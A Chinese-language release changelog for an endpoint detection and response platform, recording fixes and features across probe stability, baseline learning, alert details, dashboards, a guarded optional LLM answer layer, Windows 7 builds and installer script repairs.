- 事件类保留期 7 天（每天 02:10 分批 5000 行清理），可用 `XDR_EVENT_RETENTION_DAYS` 调整；
  不加保留期的话单终端每天新增十几万行，查询会重新变慢。
- 时间范围查询加 `LIMIT 1000`：一天的全量 TRAFFIC 有十几万行，原来会返回 15.7MB JSON
  （实测 7.6s），浏览器解析直接卡死。
- 新增轻量接口 `GET /api/v1/assets/{agentId}/events?type=DNS&limit=100`（实测 15ms）。
  DNS 标签页原来每 3 秒调一次全量详情，请求永远叠着上一个没跑完的，越刷越像"没数据"。
- 探针 2.3.2：流量按 `(源, 目的, 目的端口, 协议)` 聚合上报（新增 `sessions` 字段区分长连接与反复重连），
  单次条数从 400+ 降到几十；服务端再按类型封顶（TRAFFIC 300 / DNS 200）。
- 探针 2.3.2：单实例互斥（Windows 命名互斥量 / Linux 文件锁）。计划任务的
  `MultipleInstancesPolicy` 只挡"任务再起一个"，用户手工双击或升级时新旧进程并存仍会双开，
  后果是 `cache.db` 抢写（`database is locked`）、重复采集、抓包句柄互相干扰。

**二、分析类页面重做（管理视图 / 运营视图 / 智能问答 / 流量与 DNS 审计）**

- 抽出看板公共骨架（`.board-*`）到全局样式，两张看板原来各自复制了一份 ~250 行 scoped 样式，
  同样的卡片在不同页面圆角/阴影/表头底色都不一样。
- 管理视图：态势结论按等级着色 + 侧栏摘要胶囊；KPI 卡改顶部色带 + 悬浮抬升；
  部门风险分加横向占比条；合规达标率改 conic-gradient 环形（不引图表库）+ 三段堆叠条。
- 运营视图：班次条改进度条 + 语义色统计卡；队列优先级带色块、告警类型码翻成中文
  （`BASELINE_VIOLATION` → 基线偏差）；误报治理加量级条；工作台补资产面与待处置列表。
- 智能问答：三栏改带圆角与阴影的独立面板；建议问题改两列卡片；回答卡把"结论"做成左侧色条 + 大字号，
  依据/动作/执行过程统一成可展开浅色区块；补齐键盘焦点环与小字对比度。
- 流量审计：新增汇总条（会话样本 / 独立目标 / 报文总数 / 协议占比 / 最近采集）、
  端口服务名（443→HTTPS）、会话数列；DNS 审计改"时间轴 + 高频域名"双栏，域名按后缀做粗分类提示。
- 两个审计标签的空态从"暂无数据"改成讲清原因（Npcap、管理员权限、Win7 产线不抓包、首个采集周期未到）。
- 资产详情右侧写死的「Agent 活跃度 99.8% / 720h」换成可核对的探针状态卡（在线状态、版本、
  最近心跳、最近流量/DNS 采集时间）。

**三、Win10 一键安装脚本窗口一直闪**

- `install-service.bat` 用 `net session` 判断管理员。该命令依赖 Server(LanmanServer) 服务，
  精简版/加固过的 Windows 10 常把它停用，于是**即便已经提权也返回失败**，脚本再 `Start-Process -Verb RunAs`
  → 新窗口还是判定失败 → 再弹…… 表现就是一层层窗口不停闪。
- 改为令牌角色判定（不依赖任何服务），并加 `--elevated` 哨兵：提权后仍不是管理员就报错 `pause` 退出，
  绝不再自我重启；提权被取消、脚本返回非 0 也都停住窗口。
- `uninstall-service.bat` 同步修复。

## v2.12.1（2026-12-12）健壮性加固：探针坏库自愈、网关 Redis 降级、异常分类

本轮做可靠性测试时抓出四处会导致"整机不可用"的问题，均已修复并加了可复跑的测试脚本。
新增 `scripts/agent_resilience_test.py`（探针 20 项）、`scripts/server_resilience_test.py`（服务端 27 项，
含停 Redis / 停 MySQL / 停单服务三组故障注入）、`scripts/server_backup.sh` 与 `server_restore.sh`。

**探针 2.3.1**

- `cache.db` 被断电写坏、磁盘写满截断或杀软隔离后，原来 `sqlite3.connect` 直接抛
  `DatabaseError: file is not a database`，探针启动即退出且每次重启都退出，现场表现是"装上没反应"。
  改为备份坏库为 `cache.db.corrupt-<时间戳>` 后重建，只丢补传队列，探针继续工作。
- 缓存写入（磁盘满 / 库被锁超时）原本会把异常抛回检测线程，丢一条事件变成丢一个检测线程；
  改为吞异常记错误日志。
- 分发包 `config.yaml` 恢复逐项注释（v2.10.0 回写配置时被 `yaml.dump` 冲掉，只剩 758 字节裸配置）；
  打包脚本优先取 `packaging/config.template.yaml`，不再拿运行态配置当模板。
- `build_release.py` 修 `--copy-to` 指向产物目录自身时的 `SameFileError`。

**网关**

- Redis 掉线时黑名单校验 `hasKey` 会挂到 Lettuce 命令超时，所有业务接口一起转圈（实测 15s 客户端超时），
  并发一上来网关线程与连接被占满，健康服务也全部不可用。现加 800ms 硬超时，超时按"未拉黑"放行：
  JWT 签名仍强校验，仅"登出立即失效"在 Redis 恢复前暂降级。实测掉线期间接口 0.84s 返回 200、
  并发 10 个全成功，Redis 恢复后登出令牌立刻 401。
- `application.yml` 显式设置 Redis `timeout` / `connect-timeout` 800ms 与主机端口环境变量。

**全局异常处理（common）**

- 畸形 JSON、错误 Content-Type、不存在的接口路径原先都落到兜底 `Exception → 500`，
  监控上看是服务故障、实际是调用方写错。现分别归为 400 / 415 / 404，不再泄露堆栈类名。

## v2.12.0（2026-12-12）告警详情说人话：从"一段 JSON"到"哪里不对、凭什么判定"

用户反馈两条：基线偏差告警详情里看不到差异，只有 JSON；其它告警也只看到一句"检测到 N 项偏差"，
不知道具体是哪几项、为什么算偏差。查下来根因是解析器读错了层级 —— 后端存的是
`{agentId, priority, eventType, eventData:{...}}` 信封，事实都在 `eventData` 里，旧代码在外层找
`type/cmd/summary`，所以永远取不到值，证据区实际一直是空的，只剩那个 JSON 折叠块。

### 一、先解包，再结构化

`utils/alertEvidence.ts` 重写：`parseAlertEvent` 统一拆信封，返回 `{ meta, data }`；
所有提取函数只吃 `data`。判定依据的每一条都来自事件里的真实字段，缺字段宁可不说，不猜。

### 二、基线偏差：差异表

`added / removed / modified` 归一成行（PROCESS 取 name、PORT 取 port、REGISTRY 取 key），
渲染成「变化 / 名称 / 路径 / PID / 变更内容」表格：新增标红、消失标灰、变更标黄，
顶部给三个计数 chip，底部提示表格可滚动、完整数据见 JSON。`modified` 兼容后端的
`{baseline, current}` 与 `before/after`、`old/new` 三种命名。

只有 PID 没有名称的空条目（进程快照里会出现）直接跳过，不占表格行。

### 三、其它告警：先说威胁是什么

- **无文件攻击**：说明是 PowerShell 脚本块（事件 4104）、未落地可执行文件；依据列 数据来源 /
  检测判定 / 处置动作 / 检测模块。`DETECTED` 明确翻成「仅检测告警，未阻断」，不写成"已处置"
- **入侵痕迹**：取证扫描可疑项数、扫描环境与耗时，证据区仍按 `isSuspicious` 抽条目
- **外设管控异常**：失败原因 / 期望策略 / 当前是否生效
- PowerShell 脚本块超过 400 字符时单列代码块，标注「Agent 截取上报，非完整脚本」——探针是把
  字段截断后上报的，开头本来就不是脚本第一行，标注清楚比让人以为是渲染截断好

### 四、看板部门排名

`-`、`无` 这类占位部门统一归「未登记部门」（逻辑本来就有），这次把两台终端的使用人登记补全：
`asset` 与 `asset_user` 的 `department` 都填了真实部门，管理视图的「未登记部门」行与
「补录后排名才完整」提示随之消失，部门排名变成 信息安全部 / 网安部 两行。

### 五、测试

- `scripts/board_test.py` 第 4 节原来断言"必须出现未登记部门 + 补录引导"，数据补全后必然失败。
  改成按数据断言：有未登记部门时该行与引导必须成对出现，全登记了则两者都不该出现（43/43）
- `ui_test.py` 45/45 通过；告警详情两类（基线偏差、PowerShell）实拍目检通过
- 发布包 `xdr-release-v2.12.0/`（只前端产物变化，backend/agent 与 v2.11.0 一致）

## v2.11.0（2026-12-12）基线学习重做：从"回头猜历史"改成"边收边学"

基线功能此前实际上不可用：库里 8 条基线有 7 条是冒烟测试造的假终端，条目内容是 `smoke-a.exe`；
真实终端一条基线都没有，学习中的基线永远停在「学习中」。这一版把学习链路整条换掉。

### 一、学习算法：不再从资产历史反推

旧实现把 `host_asset_record` 按 `last_updated` 分组当"快照"。但那是**每个指纹一条的幂等表**，
`last_updated` 只是"最后一次出现时间"——同一进程只能落在一个时间戳里，出现次数恒为 1，
频率 = 1/组数，永远低于 50% 阈值。**实测 1027 条真实进程记录，只产出 2 条**。

现在改为**边收边学**：

- 新增 `baseline_sample` 表：学习期内 Agent 每上报一轮快照，就把其中每个比对键累加一次
  （`seen_count`），基线上同步记 `sample_rounds`
- 完结时按 `seen_count / sample_rounds >= 50%` 成稿；只有一轮采样时全部纳入
- 稳定字段剔除逻辑（pid、登录时间等）保持不变
- 实测同一台终端（214 个进程）成稿 **187 条**，同一份快照复比 0 偏差，多一个进程能识别为新增

### 二、链路补齐：原来断在四个地方

| 断点 | 原状 | 现在 |
|---|---|---|
| 学习不收尾 | 有 `@EnableScheduling` 却没有任何 `@Scheduled`，168 小时后无人成稿 | 每 10 分钟扫到期学习自动完结 |
| 接口假成功 | `/learn/complete` 返回 200 void，实际什么也没做 | 返回 `rounds / sampled / kept / reason`，没成稿就说原因 |
| 学完无法重新学 | 状态永久停在 LEARNING，再点报"正在学习中" | 未成稿时复位为 INACTIVE/ACTIVE，可重新发起 |
| 探针不给数据 | `getActiveTypes` 只返回 ACTIVE，学习期终端不来快照 | LEARNING 类型也下发，终端学习期正常上报 |

### 三、页面：可学习终端改从资产清单取

- 「基线全网学习」原从**已有基线列表**取终端，列表为空就提示"没有可学习的终端"——
  而基线正是要学习的产物，等于要求先有基线才能建基线。现在改从资产清单取，已有基线的跳过
- 「定义新基线」由手输 Agent ID 改为**下拉选终端**（带主机名与在线状态）+ 采样时长（1/6/24 小时，默认 24）
- 学习中的行显示「已采 N 轮」，并新增「立即完成学习」，弹窗回显成稿条数与状态

### 四、踩到的坑

- **逻辑删除撞唯一索引**：`baseline_sample` 有 `(baseline_id, item_hash)` 唯一键，
  MyBatis-Plus 的 `delete` 是 UPDATE `deleted=1`，旧行仍在，重新学习时同 key 插入直接冲突，
  整轮样本一条都写不进去且只在日志里留 warn。改为 `@Delete` 物理清空
- 基线条目同理，成稿反复覆盖会让 `deleted=1` 的旧行无限累积，也改为物理删

自测：`scripts/baseline_learn_test.py` 27 项全绿。

## v2.10.0（2026-12-11）接入大模型：让规则引擎出底稿，模型只负责把话说顺

问答此前完全靠规则模板拼装，结论准确但读起来像报表。这一版加了「系统 → 大模型配置」，
可对接任意 OpenAI 兼容接口；**模型不可用时问答照常工作**，不会因为没配模型或接口挂了打不开。

### 一、分层：事实归规则，措辞归模型

- `AnswerEngine` 仍先用规则引擎跑完整条链路（意图识别 → 角色收敛 → Skill 查询 → 结论装配），
  得到一份含数字与结构的「底稿」；`LlmAnswerEnhancer` 只在这份底稿上做改写或追加研判
- 三种参与方式：`wording`（只润色措辞）/ `analysis`（正文原样，末尾追加「模型研判」）/ `full`（两者都做）
- 守卫（硬约束，不通过即回退）：
  - **数字白名单**：回答里出现的每个数字必须在底稿中出现过，模型新编一个就整段作废
  - **标题锁定**：规则生成的小节标题不许改动，避免模型把「判断」改成「综合分析」
  - **长度与结构**：改写后不得短于底稿 60%，不得丢段
- 失败一律降级为 `mode=rule` 并在回答上标注原因（超时 / 连接失败 / 被守卫拦下），
  回答卡片下方写明「本次为规则结果」，不假装模型参与过
- 超时默认 15s，实测 3s 超时 + 6s 慢响应时 3s 即回退，不会把请求拖到 6s

### 二、配置与接口（insight-service）

- 新增表 `xdr_insight.llm_config`（单行配置，逻辑删除，含最近一次连通测试结果）
- `GET /api/v1/insight/llm/config` 读配置（**密钥只返回掩码 + `hasApiKey`**）
- `PUT /api/v1/insight/llm/config` 保存（留空表示不改密钥，显式清空需传空串）
- `POST /api/v1/insight/llm/test` 连通测试，返回模型实际回复片段，失败给可读原因（401 / 404 / 超时 / 非 JSON）
- `GET /api/v1/insight/llm/status` 当前模式（`rule` / `hybrid`）与模型名，供页面徽标使用
- 地址容错：填根地址自动补 `/chat/completions`，填完整地址原样使用；**写操作仅 ADMIN**
- 配置读取顺序：数据库优先，回落到 `application.yml` 的 `xdr.llm.*`

### 三、页面

- 新增 `/settings/llm`「系统 → 大模型配置」：预设快填（DeepSeek / 通义千问 / Moonshot / 本地 vLLM）、
  地址拼接预览、密钥掩码显示、测试连接、作用范围三选一、状态徽标
- 智能问答页顶部徽标由固定文案改为动态：`规则模式` / `规则 + 模型`
- 回答卡片右下角加模型署名，降级时加提示条

### 四、验证

- `scripts/llm_smoke.py` 44/44（配置 CRUD、掩码、测试连接、hybrid 生效、数字守卫、超时回退、关闭回落）
- `scripts/llm_ui_test.py` 24/24（配置页交互、问答页徽标与署名、降级提示、无 JS 报错）
- 回归：问答 48/48、看板 43/43、问答页 UI 45/45，合计 204 项全绿
- 管理视角单轮 192ms、绑定终端 1406ms，接入模型后规则路径耗时不变

### 五、部署变更

- **新增一张表 `llm_config`**，升级必须执行（见 `部署说明.md` 2.3.5），不执行时配置页可打开但保存会失败
- 只替换 `insight-service-1.0.0-SNAPSHOT.jar` 与前端 `static/`，其余 8 个服务与探针包不变
- 未配置模型时系统行为与 v2.9.0 一致，可先升级再补配置

## v2.9.0（2026-12-11）管理视图与运营视图落地：同一批数据，两种看法

把 `prototype/ops-insight` 里的两块看板从静态原型做成真实页面，数据全部来自现有只读接口，
不新增库表、不新增端口。管理视图回答"要不要管、投多少、归谁"，运营视图回答"现在处理哪条、按什么顺序"。

### 一、新增接口（insight-service）

- `GET /api/v1/insight/board/manage` —— 态势结论、5 项 KPI、部门风险排名、合规达标、运营效能、重点事件、待决策事项
- `GET /api/v1/insight/board/ops` —— 班次进度与值班统计、今日待办队列、处置工作台、误报治理、值班交接
- 两个接口仍取网关透传的 `X-User-Id`，直连不带身份 401；聚合在服务端完成，实测 manage 381ms、ops 251ms
- `BoardQueryClient` 只打固定只读路径，失败返回空集合而非抛异常——少一块也要能开，不能整页 500

### 二、新增页面

- `/board/manage` 管理视图、`/board/ops` 运营视图，侧边栏「分析」分组新增两个入口，`智能分析` 更名 `智能问答`
- 三页共用顶部视图切换（管理视图 / 运营视图 / 智能问答），与原型的 seg 一致
- `scripts/board_test.py`：看板页面自测 43 项（区块渲染、空态文案、优先级排序、缺口标注、布局与报错）

### 三、数据缺口的处理（这一版的取舍）

看板最容易被当场问住的地方是"数字为什么是 0"。这里统一按三态标注，缺数据一律显示原因而不是 0：

- **部门风险排名**：`department` 为空的终端单列「未登记部门」，并提示"补录后排名才完整"；
  `-`、`无`、`未登记` 这类占位写法统一归一，避免排名里冒出一行叫 `-` 的部门
- **合规达标**：全部结果都是 `WARNING` 时**不计算达标率**（算出来是 0%，会被读成"完全不达标"），
  显示破折号并说明原因；不达标条目按 `标准+检查项+说明` 去重，同一问题不再重复刷屏
- **运营效能**：库里没有已处置告警时 MTTR 显示破折号（填 0 会被读成"处置零延迟"），并注明"处置几条后自动出现"
- **暴露面**：需要按终端端口明细聚合，asset-service 暂无该接口，如实标注 gap 而不是拿别的指标顶替
- **误报治理**：告警表没有独立误报标记字段，按「已忽略」近似统计，并在页面写明口径
- **处置工作台**：只展示进程/端口/软件/USB/登录/入侵痕迹六项，不再把 6.4 万条流量、7 千条 DNS 塞进卡片

### 四、验证

- 看板 43/43 通过（`scripts/board_test.py`，构建产物 5274 与开发服务器 5273 各跑一遍）
- 问答回归 48/48（`scripts/insight_smoke.py`，单轮 161ms / 264ms）、45/45（`scripts/ui_test.py`）全绿
- 1600×1000 与 1360 断点布局体检通过：KPI 自动降为 3 列、双栏转单栏、无横向溢出

### 五、部署变更

- 只需替换 `insight-service-1.0.0-SNAPSHOT.jar` 与前端 `static/`，其余 8 个服务不变
- **无库表变更、无新增端口**，网关路由沿用 `/api/v1/insight/**`

## v2.8.0（2026-12-11）智能问答可用化：双视角选型 + 对话体验按最佳实践重做

这一版把"能点开但不能用"的问答页变成能直接拿去演示的东西：修掉三处真实缺陷，
补齐双视角（管理 / 运营）选型，回答按视角给出不同落点，并把多轮对话、追问建议、
对象绑定这些"演示时一定会被问到"的环节做通。

### 一、三处真实缺陷（都是会被现场抓到的）

- **消息顺序可能颠倒**：`chat_message.created_at` 是秒精度 `DATETIME`，同一轮的用户消息与回答落进同一秒，
  列表按时间排序时会出现"回答排在自己问题前面"。改为 `DATETIME(3)` 并补上 `ALTER` 幂等升级语句；
  查询再加 `role` 次序兜底
- **解除绑定会"复活"**：`updateById` 默认跳过 null 字段，解绑时传 `boundId=null` 只改了 `bound_type`，
  `bound_id` 仍留在库里，下次读回来绑定又回来了，而且回答继续按老对象取数。改为解绑写空串并显式落库
- **解除绑定按钮点不动**：chip 里的 `<i>×</i>` 与 Element Plus 图标 `<i class="el-icon">` 撞选择器，
  点上去命中的是图标。换成独立 `.chip-x` 选择器，顺带修掉图标也显示成可点手型的样式问题

### 二、双视角选型（管理 / 运营）

- 角色模型加 `perspective` 字段，**2 视角 5 角色**：管理视角 = 运营总览专家、安全治理专家；运营视角 = 威胁分析专家、应急处置专家、基线合规专家
- 新增 `GET /api/v1/insight/perspectives`，`/agents` 支持 `?perspective=` 过滤；前端右栏做视角切换 + 角色卡片 + 角色边界说明（给谁看 / 回答什么 / 不回答）
- **同一句提问在不同视角给不同答案**：角色先做意图收敛（管理视角问"整改"走全网口径，不落单机条款），
  再由视角决定收尾段落——管理视角给「影响面 / 工作量 / 决策项 / 汇报口径」，运营视角给「复核入口 / 验证方式 / 注意事项」
- 管理视角的动作改为决策级（批准取证、批准隔离、按事件上报、生成周报、下发整改任务），不再给运维操作按钮

### 三、对话体验（按最佳实践补齐）

- 多轮上下文：没命中关键词的追问句（"那这台呢"）继承上一轮意图，不再重新猜；结论仍每轮重新取数，不复述过期判断
- 追问建议：每条回答给 3 条可点击的下一步问题，按角色与意图分别配置
- 问题焦点细分：同一角色下"能不能过测评 / 要花多少人力 / 谁来整改"分别给不同落点，避免"问什么都一样"
- 关联对象改为**按主机名/IP 搜索选择**（新增 `GET /api/v1/insight/targets`），不再要求用户去资产页复制 32 位 agentId
- 前端：会话重命名、回答复制、失败重试卡、回到最新、输入框自适应高度、视角感知的占位文案、
  有序/无序列表渲染、依据与执行过程折叠（依据 ≤3 条默认展开）、时间分隔条、Skill 区默认折叠

### 四、演示与自测工具

- `scripts/start-demo.ps1`：一键拉起 MySQL/Redis 容器 + 后端 9 服务 + 前端开发服务器，并做端口与登录健康检查
- `scripts/insight_smoke.py`：接口层 48 项断言（视角/角色目录、会话增删改查、5 角色提问、多轮继承、绑定取数、越权与无头访问）
- `scripts/cdp.py` + `scripts/ui_test.py`：基于本机 Chrome CDP 的页面自测 45 项（视角切换、欢迎态、四段渲染、追问、输入发送、绑定/解绑、重命名、删除、布局体检、控制台错误）
- `docs/demo_guide_v2.8.0.md`：8 分钟演示脚本（管理视角 → 运营视角 → 同题对比），含兜底话术

### 五、部署变更（必须做）

- 执行 `init-sql/init.sql` 中 `xdr_insight` 段的 `ALTER TABLE chat_message` 两条语句（幂等，仅把时间字段补成毫秒精度；`chat_session.last_active_at` 同理）
- 其余无新增库表、无新增端口；沿用 v2.7.0 的 `insight-service` 容器与网关路由

### 六、验证

- 接口 48/48 通过（`scripts/insight_smoke.py`）：管理视角单轮 265ms、绑定终端单轮 195ms
- 页面 45/45 通过（`scripts/ui_test.py`，真实 Chrome + CDP，1440×900）：无 JS 报错、无横向溢出、输入区在视口内
- 三种分辨率 1280×720 / 1440×900 / 1920×1080 布局体检通过（页面高度贴合视口，不再多出 1px 溢出滚动条）

### 七、性能修复（12-11 晚间回归发现）

- **现象**：绑定终端后单轮问答从 195–301ms 涨到 1.0–3.5s，连续提问没有改善
- **根因**：执行过程第 3 步「取终端属性与进程端口」耗时 2510ms（其余三步 32–52ms）。该步调
  `/assets/{agentId}/summary`，其中按类型计数走 `idx_agent_fp`，需回表过滤 `status`/`deleted` 再分组；
  单机快照累计到 12.7 万行后代价放大（`EXPLAIN` 显示 `rows=127312`、`Extra: Using where`）
- **修复**：`host_asset_record` 补覆盖索引 `idx_agent_status_type (agent_id, status, deleted, asset_type)`，
  查询改走 index-only scan（`Extra: Using index`）。该步 2510ms → 84–112ms，单轮总计 190–225ms
- **部署**：`init.sql` 的建表语句已含该索引，并附幂等升级语句；存量库按 `部署说明 2.3.3` 执行一段
  （26 万行实测约 23 秒，MySQL 8 在线 DDL 不锁写）。不执行不影响功能，只是单机问答慢

## v2.7.0（2026-12-10）智能分析会话功能落地：insight-service + 会话三栏 + 规则模式回答引擎

S1 第一阶段：只做会话与回答骨架。4 个角色、7 个只读 Skill，SSE 流式与动作确认审计留到下一阶段。

### 一、新增 insight-service（8008）与库 xdr_insight

- `chat_session`（会话：归属用户、标题、当前角色、绑定实体、消息数、活跃时间）、`chat_message`（消息：结论 / 正文 / 结构化 payload 分列存）、`insight_skill_pref`（Skill 启停，按用户维度）
- 会话**仅本人可见**：身份一律取网关透传的 `X-User-Id`，直连 8008 不带该头直接 401；带别人的 id 访问返回"会话不属于当前用户"
- 消息 payload 用 LONGTEXT 存 JSON，读取时拆平成 `confidence / evidence / actions / steps` 返回，前端无需二次解析
- 过期清理：每天 03:20 删除超过 30 天未活跃的会话（设计文档 11.5）

### 二、规则模式回答引擎（无模型依赖）

- 链路：意图识别 → 角色路由 → 查询计划 → 调预置查询 → 装配依据 → 提议动作，7 步全部是确定性代码
- 意图识别用关键词打分（8 类意图），命中词与分数可复现，不靠模型猜
- **空结果显性化**：查询结果分 `ok / empty / failed` 三态，"查到接口但无数据"与"调用失败"在依据卡上颜色与文案都不同，不吃掉也不混算
- 置信度按意图区分：单机意图（失陷/基线/合规/策略）未绑定终端才扣分；问全网态势不因没绑定而压低
- 动作只出方案（`needConfirm=true`），本轮没有任何自动执行路径

### 三、7 个只读 Skill

`asset.stats` / `asset.detail` / `alert.stats` / `alert.recent` / `baseline.stats` / `compliance.result` / `policy.effective`，
全部 `permission=read`，manifest 只写 `query_ref`，实现方拼不出 SQL。

### 四、两处真实缺陷在联调中暴露并修掉

- **告警不按终端过滤会串台**：原实现取"近期告警"不带 agentId，导致"这台机器有 8 条高危"实际是全网数据被算到某台机器头上——这是最容易被当真的错，已改为按绑定的 agentId 过滤，并在文案上区分"全网口径"与"该终端明细"
- **资产详情接口 4 秒拖垮回答链路**：`/assets/{agentId}/details` 会逐条反序列化 17 万条快照记录（TRAFFIC 15.5 万 + DNS 1.5 万）再加三次事件查询与两次跨服务调用。新增 `GET /assets/{agentId}/summary`，用一条 `GROUP BY asset_type` 聚合 SQL，实测 3.7s → 0.7s；智能问答改调它，资产页不受影响

### 五、前端「智能分析」页（/insight）

- 三栏：会话列表（搜索 / 新建 / 删除）· 对话区（欢迎态快捷提问、结论卡、执行过程折叠、依据卡、动作按钮）· 右栏（4 角色切换 / 会话上下文 / Skill 开关）
- 首次提问自动建会话并用问题前 30 字作标题；切角色、换关联对象都会同步到会话，追问时自动继承绑定
- 回答正文只做加粗与换行的轻量渲染（不走 HTML 透传），`<` `>` 已转义

### 六、部署变更（必须做）

- 新增库与表：执行 `init-sql/init.sql` 中的 `xdr_insight` 段（幂等，只建库建表并授权，不动其他库）
- `docker-compose.yml` 加 `insight-service`，网关加 `XDR_INSIGHT_URI=http://insight-service:8008` 与 `/api/v1/insight/**` 路由（走 JWT，不进白名单）
- 端口清单 `scripts/service-map.ps1` 扩到 8008；发布目录 `xdr-release-v2.7.0/`（9 个 jar）

### 七、验证

- 接口层 29 项断言全通过：登录、角色/Skill 目录、全网会话、单机会话（终端属性 ok / 告警按终端过滤）、追问继承绑定、会话列表与详情、角色切换、Skill 启停、401 与越权拒绝、删除后列表不含
- 页面层 16 项断言全通过（真实 Chrome + CDP）：三栏渲染、欢迎态快捷提问、回答四段齐全、执行过程可展开、动作按钮、新建会话、关联对象弹窗、角色切换、无控制台错误

## v2.6.1（2026-12-10）智能问答原型：多智能体 + 可扩展 Skill，Win7 采集缺口入待办

原型迭代，无服务端代码改动。

### 一、原型新增「智能问答」视图（第三视图，保留原管理/运营两视图不动）

- 三栏结构：会话列表（含历史会话与新建）、对话区、右栏（智能体 / Skill / 会话上下文）
- 回答按三段式渲染：**结论（含置信度）→ 依据（每条可下钻）→ 动作（需人工确认）**，另加可折叠的「执行过程」（调了哪些预置查询、各命中几条、耗时）
- 静态样例含三轮对话：失陷研判、同 C2 关联终端追问、切换应急处置专家问处置顺序，用来说明"判断"与"处置"两种输出模板的差别
- 交互：视图切换、4 个智能体切换、7 个 Skill 启停（与输入区 chip 双向同步）、快捷提问、新建会话、发送后模拟查询（四个角色各一套回答模板）、执行过程展开收起

### 二、设计文档补 §11（docs/design_ops_intelligence_agent_v1.md）

- 四个角色的职责边界表：运营总览 / 威胁分析 / 应急处置 / 基线合规，明确"分析角色只出判断、处置角色只编顺序"，避免同一角色为闭环而倾向下动作
- Skill 契约：manifest 字段 + 5 条硬约束（只能调预置查询 / 三档权限 read-confirm-deny / 结果带 provenance / 空结果必须显性化 / 三种注册方式）
- 回答生成链路 8 步，只有"措辞"可交给模型，其余为确定性代码 → 降级是体验降级而非能力降级
- 会话与上下文规则、9 个接口（含 SSE 事件最小集合）、4 阶段落地顺序

### 三、Win7 采集缺口写入待办（docs/optimization_backlog.md 第四节，编号 13–18）

- 逐行核查后确认 3 项"必查数据在 Win7 静默为空"：USB 接入史（`Get-PnpDevice` 不存在）、WMI 事件订阅（`Get-CimInstance` 不存在且无降级）、计划任务（降级按英文表头取列，中文系统恒空）
- 另 3 项：DNS 缓存同因恒空、短命进程命令行漏采、采集失败不可见且 `capabilities()` 从不上报
- 合计约 2.5 人日，标注 #13–#15 应优先于任何新增功能

## v2.6.0（2026-12-10）Win7 探针产线、基线全网模板、策略字段真正生效

这一版解决审计里"执行面是空壳"的三件事：Win7 能跑、基线能规模化、策略配了真生效。

### 一、Windows 7 可用（P2-3）

- 新增 Win7 产线：Python 3.8.20 + 锁定依赖（psutil 5.9.8 / requests 2.31.0 / PyYAML 6.0.1 / APScheduler 3.10.4 / cryptography 41.0.7 / watchdog 3.0.0 / pywin32 306 / PyInstaller 5.13.2），产物 `xdr-agent-win.exe` 内嵌 `python38.dll`，外层只导入 5 个系统 DLL，**无 PathCch 依赖**（实测校验脚本 `tools/check_win7_pe.py`）
- `xdr-agent-win.spec` 参数化：`XDR_TARGET=win7` 时剔除 scapy（新版 Npcap 要求 Win10+）并关闭 UPX，同时把 `vcruntime140.dll` / `vcruntime140_1.dll` 打进包（Win7 出厂不带 VC++ 2015+ 运行库）
- 修复 3.8 上"打包成功但启动即崩"的递归缺陷：`main.py` 的 Popen 补丁里用 `platform.system()` 判断系统，而 3.8 的 `platform.system()` 在 Windows 上会执行 `ver` 命令 → 与本补丁互相递归，改为 `sys.platform` 常量判断
- 新增 `agent/core/platform_info.py` 能力探测：`commandLine`（4688 是否含命令行）、`scriptBlockLog`（4104）、`traffic`（scapy + Npcap），启动日志打印一行降级摘要，现场排查"为什么没告警"先看这行
- 代码侧三处降级：`traffic_collector` 的 scapy 改为可选导入；`command_monitor` 对 4688 空命令行直接跳过（Win7 上不再拿空串去误命中通配规则）；`command_monitor` 的 4688 解析补 `NewProcessId`（BLOCK 要用）
- `build_release.py` 支持 `--variant win7`，产出 `xdr-agent-win7.zip`（16.3 MB），README 换成 Win7 专用版，写明 **必须装 KB2999226**、只支持 Win7 SP1、三项功能降级
- 服务端 `UpgradeService.agentFileName` 认 `win7/windows7`，下载页加"Windows 7 专用版"入口

### 二、基线从"用不动"变成"能规模化"（P1-3）

- **修 pid 参与判定**：`doCompare` 比对前按类型剔除不稳定字段（PROCESS 的 pid/cpuPercent/username/startTime、PORT 的 pid/processName/state、LOGIN 的 loginTime、USB 的 mountPoint、SOFTWARE 的 installDate），偏差数不再恒等于进程数
- **全网模板基线**：模板用 `agentId=__GLOBAL__` 表达，`scope` 字段以 `@TableField(exist=false)` 返回，**不给线上库加列**，升级不需要先跑 ALTER
- **模板自动落地**：终端上报快照时本地无基线则回退模板，并自动为该终端建一条本地 ACTIVE 基线（含 items），页面可见、后续比对不再走模板；`getActiveTypes` 同时下发模板类型，终端才会来数据
- 新接口：`POST /baselines/{id}/promote`（设为模板）、`GET /baselines/templates`、`DELETE /baselines/templates/{type}`
- 前端基线页操作列新增"设为全网模板"，仅允许 ACTIVE 状态

### 三、策略字段真正生效（P2-1）

- `policy_sync` 新增两项应用：`commands.rules` 下发到命令监控、`usb` 下发到 USB 管控
- 命令规则带 `action: BLOCK` 时，命中即终止进程（4688 的 `NewProcessId` 转 int 后 `terminate → kill`），并强制上报（不受 `min_level` 过滤）；告警体新增 `action` 与 `blocked` 字段，未拿到 pid 时如实标 `blocked=false`
- 新增 `agent/detector/usb_control.py`：`usb.enabled + mode` 写注册表（BLOCK → USBSTOR Start=4；READ_ONLY → StorageDevicePolicies WriteProtect=1；关闭 → 恢复 3/0），并每 30 秒巡检可移动盘接入并告警
- 语义如实标注：注册表策略对**新插入**设备生效，已插入的需重新插拔；用户态做不到"拒绝创建进程"，BLOCK 的实际动作是"命中即终止"

### 四、安装脚本（P0 一并处理）

- `service.ps1`：`$PSScriptRoot` 改为兼容写法（PS 2.0 下为 null，Win7 未装 WMF 5.1 会整个中断）；`icacls` 改走 `cmd /c` 双引号（PS 2.0 不重新加引号，路径含空格会报参数无效）；启动等待从固定 6 秒改为 30 秒轮询
- 目录授权收窄：程序目录 Users 只读（RX），`logs`/`cache` 可写，`cache.db` 单独授 M —— 消除"普通账户替换 exe 后下次重启拿 SYSTEM"的本地提权
- 计划任务补 5 分钟 `TimeTrigger`：`RestartOnFailure` 对 `taskkill /F`（0x41306）不触发，靠"定时试图启动 + IgnoreNew"才能真正兜住被杀场景
- 复制文件时保留 `config.yaml` / `.agent_token` / `cache.db` / `.secret` / `logs` / `cache`：**重装/升级不再丢 agent_id**，不会再变成一台新资产

### 五、运营分析智能体（设计 + 原型）

- `docs/design_ops_intelligence_agent_v1.md`：定位、能力边界、数据来源、三种分析模式（规则/大模型/混合）、接口设计、安全约束、四期落地
- `prototype/ops-insight/index.html`：静态原型（态势总览 + 智能问答 + 今日建议三栏），无外部依赖，直接打开可看
- 实现待确认后启动，建议先做规则模式（P0），大模型作为可选增强

